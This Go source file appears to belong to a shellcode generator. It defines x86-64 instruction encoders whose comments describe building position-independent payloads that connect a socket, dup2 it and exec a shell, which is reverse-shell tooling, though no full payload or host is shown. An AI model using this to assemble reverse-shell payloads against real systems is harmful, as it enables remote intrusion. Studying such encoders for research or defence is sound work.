package scgen

import "fmt"

// Minimal x86-64 instruction encoder.
//
// SAME DISCIPLINE AS arm64.go, DIFFERENT PROBLEM. AArch64 instructions are all
// four bytes, so a layout can be counted. x86-64 instructions are 1 to 7 bytes
// here, which means the string table's position depends on the exact encoding
// of every instruction before it — and a RIP-relative displacement is measured
// from the END of its own instruction, not its start. Both are easy to get
// wrong by a few bytes, and the symptom is a payload that executes a string.
//
// Every encoding below was checked against the bytes a real assembler produces
// for the same mnemonic:
//
//	lea rdi, [rip+0x2b]   48 8d 3d 2b 00 00 00
//	lea rsi, [rip+0x2c]   48 8d 35 2c 00 00 00
//	lea rdx, [rip+0x28]   48 8d 15 28 00 00 00
//	push 0                6a 00
//	push rdx              52
//	push rsi              56
//	push rdi              57
//	mov  rsi, rsp         48 89 e6
//	xor  edx, edx         31 d2
//	mov  eax, 59          b8 3b 00 00 00
//	syscall               0f 05
//	mov  edi, 1           bf 01 00 00 00
//	mov  eax, 60          b8 3c 00 00 00
//
// Those are asserted as known-answer tests in amd64_test.go.

// x86-64 register numbers, in the order the instruction encodings use.
const (
	regRAX = 0
	regRDX = 2
	regRSI = 6
	regRDI = 7
	regRSP = 4
	// rbx is callee-saved AND untouched by the syscall instruction (which
	// clobbers rcx and r11), so it is where a socket descriptor can be parked
	// across the calls that follow.
	regRBX = 3
)

// leaRIP encodes LEA <reg>, [RIP + disp32].
//
// RIP-RELATIVE IS WHY THE PAYLOAD IS POSITION-INDEPENDENT. There is no absolute
// address and no relocation; the displacement is added to the address of the
// NEXT instruction, which is what makes the arithmetic in the caller fiddly and
// worth a test.
//
// Encoding: REX.W (48) + 8D + ModRM with mod=00, rm=101 (RIP-relative) and the
// register in the reg field, then the 32-bit displacement little-endian.
func leaRIP(reg int, disp int32) []byte {
	modrm := byte(0x05 | (reg&7)<<3) // mod=00, reg=reg, rm=101
	return []byte{0x48, 0x8D, modrm,
		byte(disp), byte(disp >> 8), byte(disp >> 16), byte(disp >> 24)}
}

// pushImm8 encodes PUSH imm8, which is SIGN-EXTENDED to 64 bits. That is why
// pushing 0 is two bytes rather than ten, and also why it must never be used
// for a value above 0x7f.
func pushImm8(v int8) []byte { return []byte{0x6A, byte(v)} }

// pushReg encodes PUSH r64 as the single-byte 0x50+rd form.
func pushReg(reg int) []byte { return []byte{byte(0x50 + (reg & 7))} }

// movRegReg64 encodes MOV r64, r64 (REX.W + 89 /r, so the SOURCE is in the reg
// field and the destination in rm).
func movRegReg64(dst, src int) []byte {
	return []byte{0x48, 0x89, byte(0xC0 | (src&7)<<3 | (dst & 7))}
}

// xorRegReg32 encodes XOR r32, r32. Used to zero a register: the 32-bit form
// clears the whole 64-bit register, and it is two bytes instead of seven.
func xorRegReg32(dst, src int) []byte {
	return []byte{0x31, byte(0xC0 | (src&7)<<3 | (dst & 7))}
}

// movImm32 encodes MOV r32, imm32 (B8+rd). The 32-bit form is used on purpose:
// it zero-extends to 64 bits, so it is both shorter than the REX.W form and
// leaves the register fully defined.
func movImm32(reg int, v uint32) []byte {
	return []byte{byte(0xB8 + (reg & 7)),
		byte(v), byte(v >> 8), byte(v >> 16), byte(v >> 24)}
}

// syscallIns is the SYSCALL instruction.
func syscallIns() []byte { return []byte{0x0F, 0x05} }

// testRegReg64 encodes TEST <reg>, <reg> — REX.W 85 /r with both operands the
// same register, which sets ZF when the value is zero and clobbers nothing.
//
// NEEDED BECAUSE A SYSCALL'S RESULT HAS TO BE CHECKED. On Linux a failing
// syscall returns -errno in rax, and connect() returns 0 on success. The first
// darwin version of this stub skipped the check, dup2'd onto a failed
// descriptor and exec'd a shell on a dead socket — measured, not imagined.
func testRegReg64(reg int) []byte {
	return []byte{0x48, 0x85, byte(0xC0 | (reg&7)<<3 | (reg & 7))}
}

// jnzRel8 encodes JNZ with a signed 8-bit displacement measured from the END of
// the instruction, which is two bytes long. A rel8 reaches -128..+127, so the
// caller must check the distance — this returns an error rather than silently
// truncating, because a truncated branch lands in the middle of an instruction.
func jnzRel8(disp int) ([]byte, error) {
	if disp < -128 || disp > 127 {
		return nil, fmt.Errorf("scgen: jnz displacement %d does not fit in a rel8; the stub "+
			"has grown past what a short branch reaches", disp)
	}
	return []byte{0x75, byte(int8(disp))}, nil
}
